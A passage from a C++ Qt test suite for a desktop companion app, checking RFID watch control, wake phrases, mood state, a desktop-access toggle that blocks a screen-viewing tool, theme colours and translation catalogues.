        QTRY_VERIFY_WITH_TIMEOUT(port->written.count("rfid read") >= 3, 8000);
        const int stops = port->written.count("^C");
        backend.command({{"cmd", "watch"}, {"text", "off"}});
        QVERIFY(!backend.watching());
        QTRY_COMPARE(port->written.count("^C"), stops + 1);
        QTRY_VERIFY(!backend.flipper().busy());
        const int reads = port->written.count("rfid read");
        QTest::qWait(900);
        QCOMPARE(port->written.count("rfid read"), reads);
    }

    void wakePhrasesAreSpelledForTheRecognizer()
    {
        QCOMPARE(Wake::spoken({"Hey Wexbide", "  hey   dolphin ", "hey wex bide", ""}),
                 QStringList({"hey wex bide", "hey dolphin"}));
    }

    void stateCarriesWhatThePluginDraws()
    {
        QTemporaryDir dir;
        Backend backend(dir.path(), false);
        QSignalSpy changes(&backend, &Backend::stateChanged);
        backend.setMood("excited");
        QVERIFY(!changes.isEmpty());
        const QJsonObject state = backend.state();
        QCOMPARE(state.value("mood").toString(), QString("excited"));
        QCOMPARE(state.value("animation").toObject().value("name").toString(), QString("L1_Furippa1_128x64"));
        // The wake word is off until it is switched on.
        QCOMPARE(state.value("wake").toObject().value("enabled").toBool(), false);
        QCOMPARE(state.value("mic").toString(), QString("idle"));

        // His view of the desktop is on until it is switched off; off, the
        // tools can't be run even by name.
        QCOMPARE(state.value("desktop").toObject().value("enabled").toBool(), true);
        QVERIFY(!backend.command({{"cmd", "desktop"}, {"text", "sideways"}}).value("ok").toBool());
        QVERIFY(backend.command({{"cmd", "desktop"}, {"text", "off"}}).value("ok").toBool());
        QCOMPARE(backend.state().value("desktop").toObject().value("enabled").toBool(), false);
        QVERIFY(backend.desktopLine().contains("switched off"));
        QJsonObject look;
        backend.runTool("look_at_desktop", {}, [&look](const QJsonObject &result) { look = result; });
        QVERIFY(look.value("error").toObject().value("message").toString().contains("switched off"));
        backend.command({{"cmd", "desktop"}, {"text", "on"}});

        // The frames the plugin loads are written in playing order.
        const QJsonObject index = Lcd::exportAnimations(dir.path() + "/frames");
        QCOMPARE(index.size(), 11);
        const int frames = index.value("L1_Tv_128x47").toObject().value("frames").toInt();
        QVERIFY(frames > 1);
        QVERIFY(QFile::exists(QString("%1/frames/L1_Tv_128x47/%2.png").arg(dir.path()).arg(frames - 1)));
        QCOMPARE(QImage(dir.path() + "/frames/L1_Tv_128x47/0.png").size(), QSize(128, 64));
    }

    // --- theme and translator ---

    void themeFallsBack()
    {
        QTemporaryDir dir;
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#FFD60A"));
        QCOMPARE(theme.accentForeground(), QString("black"));
    }

    void themeReadsAccent()
    {
        QTemporaryDir dir;
        QDir(dir.path()).mkpath("theme");
        write(dir.path() + "/theme/colors.toml", "accent = \"#112233\"\n");
        Theme theme(dir.path());
        QCOMPARE(theme.accent(), QString("#112233"));
        QCOMPARE(theme.accentForeground(), QString("white"));
    }

    void themeFollowsHyprlandRounding()
    {
        QTemporaryDir dir;
        const QString response = dir.filePath("response.json"), command = dir.filePath("hyprctl");
        write(command, "#!/bin/sh\ncat '" + response.toUtf8() + "'\n");
        QVERIFY(QFile::setPermissions(command, QFile::ReadOwner | QFile::WriteOwner | QFile::ExeOwner));
        write(response, "{\"int\":0}");

        Theme theme(dir.path(), nullptr, command);
        QCOMPARE(theme.radius(), 0);
        write(response, "{\"int\":6}");
        QTRY_COMPARE(theme.radius(), 6);
    }

    void translatorFallsBackToEnglish()
    {
        QTemporaryDir dir;
        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.language(), QString("en"));
        QVERIFY(translator.translate("Main", "Quit").isNull());
    }

    void translatorFollowsTheLanguageFile()
    {
        QTemporaryDir dir;
        write(dir.path() + "/language", "pt-BR\n");
        write(dir.path() + "/pt.json", R"({"Save": "Guardar", "Open": "Abrir"})");
        write(dir.path() + "/pt-BR.json", R"({"Save": "Salvar"})");

        Translator translator(dir.path() + "/language", dir.path());
        QCOMPARE(translator.language(), QString("pt-BR"));
        QCOMPARE(translator.translate("Main", "Save"), QString("Salvar"));
        QCOMPARE(translator.translate("Main", "Open"), QString("Abrir"));
        QVERIFY(translator.translate("Main", "Quit").isNull());
    }

    void danishCatalogCoversEveryString()
    {
        // Every visible string in the sources has a Danish translation that
        // keeps its placeholders.
        QFile catalog(QFINDTESTDATA("../src/i18n/da.json"));
        QVERIFY(catalog.open(QIODevice::ReadOnly));
        const QJsonObject danish = QJsonDocument::fromJson(catalog.readAll()).object();
        // Written with escapes rather than a raw string, which moc's parser trips over.
        static const QRegularExpression call("\\b(?:qsTr|tr)\\(\"((?:[^\"\\\\]|\\\\.)*)\"");
        const QDir sources(QFileInfo(catalog.fileName()).absolutePath() + "/..");
        int found = 0;
        for (const auto &name : sources.entryList({"*.qml", "*.cpp"})) {
            QFile file(sources.filePath(name));
            QVERIFY(file.open(QIODevice::ReadOnly));
            auto matches = call.globalMatch(QString::fromUtf8(file.readAll()));
            while (matches.hasNext()) {
                const QString text = matches.next().captured(1);
                ++found;
                QVERIFY2(danish.contains(text), qPrintable("untranslated: " + text));
                for (const QString placeholder : {"%1", "%2"})
                    QCOMPARE(danish.value(text).toString().contains(placeholder), text.contains(placeholder));
            }
        }
        QVERIFY(found > 30);
    }

private:
    static QJsonArray desktopClients()
    {
        const auto client = [](const QString &address, const QString &app, const QString &title, int workspace,
                               int history, bool mapped = true) {
            return QJsonObject{{"address", address}, {"class", app}, {"title", title}, {"mapped", mapped},
                               {"hidden", false}, {"focusHistoryID", history},
                               {"at", QJsonArray{10, 36}}, {"size", QJsonArray{900, 700}},
                               {"workspace", QJsonObject{{"id", workspace}, {"name", workspace < 0 ? QString("special:scratch")
                                                                                                 : QString::number(workspace)}}}};
        };
        return {client("0xa1", "chromium", "Inbox - Mail", 1, 0), client("0xb2", "Alacritty", "nvim", 2, 1),
                client("0xc3", "org.gnome.Calculator", "Calculator", -98, 2), client("0xd4", "ghost", "", 1, 3, false)};
    }

    static QJsonArray desktopMonitors()
    {
        return {QJsonObject{{"name", "eDP-1"}, {"focused", true},
                            {"activeWorkspace", QJsonObject{{"id", 1}, {"name", "1"}}},
                            {"specialWorkspace", QJsonObject{{"id", -98}, {"name", "special:scratch"}}}}};
    }

    static void write(const QString &path, const QByteArray &contents)
    {
        QFile file(path);
        QVERIFY(file.open(QIODevice::WriteOnly));
        file.write(contents);
    }
};

QTEST_MAIN(WexxyTests)
#include "wexxy_tests.moc"
